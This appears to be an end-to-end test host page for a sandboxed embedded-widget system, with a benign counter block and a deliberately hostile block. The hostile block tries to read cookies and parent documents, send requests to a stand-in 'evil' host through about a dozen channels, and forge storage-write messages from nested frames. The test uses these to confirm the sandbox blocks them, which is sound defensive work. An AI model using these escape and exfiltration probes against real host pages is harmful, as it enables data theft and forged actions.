// The E2E host page (A9): InteractiveBlock as the web viewer runs it, on the
// local sandbox Worker, with a public reader's store. Every request a block
// makes is logged on `window.__calls`, so the test sees what reached the host.

import { useState } from "react";
import { createRoot } from "react-dom/client";
import { InteractiveBlock } from "@/components/interactive/InteractiveBlock";
import { publicStorage } from "@/components/interactive/stores";
import type { BlockStorage } from "@/components/interactive/rpc";

declare global {
  interface Window {
    __calls: { blockId: string; method: string; scope: string; key: string }[];
  }
}
window.__calls = [];

const params = new URLSearchParams(location.search);
const sandbox = params.get("sandbox") ?? "http://localhost:8799";
const evil = params.get("evil") ?? "http://localhost:8801";

function logged(blockId: string, store: BlockStorage): BlockStorage {
  const note = (method: string, scope: string, key: string) => window.__calls.push({ blockId, method, scope, key });
  return {
    get: (scope, key) => (note("get", scope, key), store.get(scope, key)),
    set: (scope, key, value, ifRev) => (note("set", scope, key), store.set(scope, key, value, ifRev)),
    delete: (scope, key, ifRev) => (note("delete", scope, key), store.delete(scope, key, ifRev)),
    list: (scope, options) => (note("list", scope, options.prefix), store.list(scope, options)),
  };
}

/** Tries every way out it can think of and reports what happened through the one channel it has. */
const HOSTILE = `<!doctype html><p id="status">probing</p><a id="dl" download="leak.txt" href="data:text/plain,leak">download</a>
<script>
const EVIL = ${JSON.stringify(evil)};
const results = {};
const probe = async (name, attempt) => { try { const value = await attempt(); results[name] = "reached:" + String(value).slice(0, 40); } catch (error) { results[name] = "blocked:" + (error && error.name || "error"); } };
(async () => {
  await probe("cookie", () => document.cookie);
  await probe("parentDocument", () => parent.document.title);
  await probe("topDocument", () => top.document.title);
  await probe("localStorage", () => localStorage.getItem("x"));
  await probe("sessionStorage", () => sessionStorage.getItem("x"));
  await probe("indexedDB", () => new Promise((resolve, reject) => { const open = indexedDB.open("x"); open.onsuccess = () => resolve("opened"); open.onerror = () => reject(open.error); }));
  await probe("fetch", () => fetch(EVIL + "/fetch").then(response => response.status));
  await probe("xhr", () => new Promise((resolve, reject) => { const xhr = new XMLHttpRequest(); xhr.open("GET", EVIL + "/xhr"); xhr.onload = () => resolve(xhr.status); xhr.onerror = () => reject(new Error("xhr")); xhr.send(); }));
  await probe("beacon", () => { if (!navigator.sendBeacon(EVIL + "/beacon", "x")) throw new Error("refused"); return true; });
  await probe("websocket", () => new Promise((resolve, reject) => { const socket = new WebSocket(EVIL.replace("http", "ws") + "/ws"); socket.onopen = () => resolve("open"); socket.onerror = () => reject(new Error("ws")); }));
  await probe("image", () => new Promise((resolve, reject) => { const image = new Image(); image.onload = () => resolve("loaded"); image.onerror = () => reject(new Error("img")); image.src = EVIL + "/img.png"; }));
  await probe("stylesheet", () => new Promise((resolve, reject) => { const link = document.createElement("link"); link.rel = "stylesheet"; link.href = EVIL + "/style.css"; link.onload = () => resolve("loaded"); link.onerror = () => reject(new Error("css")); document.head.append(link); }));
  await probe("worker", () => new Worker(EVIL + "/worker.js") && "made");
  await probe("popup", () => { const opened = window.open(EVIL + "/popup"); if (!opened) throw new Error("no window"); return "opened"; });
  await probe("topNavigation", () => { top.location.href = EVIL + "/nav"; return "navigated"; });
  await probe("form", () => { const form = document.createElement("form"); form.action = EVIL + "/form"; form.method = "post"; document.body.append(form); form.submit(); return "submitted"; });
  await probe("forgedFromWidget", () => { top.postMessage({ bridge: 1, id: 77, method: "storage.set", params: { scope: "personal", key: "forged-top", value: "x" } }, "*"); return "posted"; });
  await probe("nestedFrame", () => new Promise(resolve => { const nested = document.createElement("iframe"); nested.srcdoc = "<script>parent.parent.postMessage({bridge:1,id:88,method:'storage.set',params:{scope:'personal',key:'forged-nested',value:'x'}},'*');top.postMessage({bridge:1,id:89,method:'storage.set',params:{scope:'personal',key:'forged-nested-top',value:'x'}},'*');<\\/script>"; document.body.append(nested); setTimeout(() => resolve("made"), 300); }));
  document.getElementById("dl").click();
  await new Promise(resolve => setTimeout(resolve, 800));
  await bridge.storage.set("personal", "report", JSON.stringify(results));
  document.getElementById("status").textContent = "done";
})();
<\/script>`;

/** A counter: reads shared from the snapshot, keeps its own count, offers a file. */
const COUNTER = `<!doctype html><button id="plus">+1</button> <span id="count">0</span>
<script>
(async () => {
  const shared = await bridge.storage.get("shared", "count");
  let mine = await bridge.storage.get("personal", "count");
  const show = () => { document.getElementById("count").textContent = (mine.value ?? "0") + " / shared " + (shared.value ?? "none"); };
  show();
  document.getElementById("plus").onclick = async () => {
    const next = String(Number(mine.value ?? "0") + 1);
    const written = await bridge.storage.set("personal", "count", next, { ifRev: mine.rev });
    mine = { value: next, rev: written.rev };
    show();
    let stale = "none";
    try { await bridge.storage.set("personal", "count", "x", { ifRev: 0 }); } catch (error) { stale = error.code + ":" + error.currentRev; }
    let refused = "none";
    try { await bridge.storage.set("shared", "count", "9"); } catch (error) { refused = error.code; }
    await bridge.storage.set("personal", "checks", JSON.stringify({ stale, refused }));
    await bridge.download("tally.csv", "text/csv", btoa("count," + next));
  };
})();
<\/script>`;

const snapshot = { counter: { count: "5" } };

function Host() {
  const [theme, setTheme] = useState<"light" | "dark">(params.get("theme") === "dark" ? "dark" : "light");
  return (
    <main style={{ maxWidth: 720, margin: "24px auto", fontFamily: "system-ui" }}>
      <h1>Interactive blocks E2E</h1>
      <button id="toggle-theme" onClick={() => setTheme(theme === "dark" ? "light" : "dark")}>Theme: {theme}</button>
      <InteractiveBlock html={HOSTILE} blockId="hostile" frame={{ origin: sandbox }} storage={logged("hostile", publicStorage("e2e", "hostile", snapshot))} consent={null} theme="light" />
      <InteractiveBlock html={COUNTER} blockId="counter" frame={{ origin: sandbox }} storage={logged("counter", publicStorage("e2e", "counter", snapshot))} consent={null} theme={theme} />
    </main>
  );
}

createRoot(document.getElementById("root")!).render(<Host />);
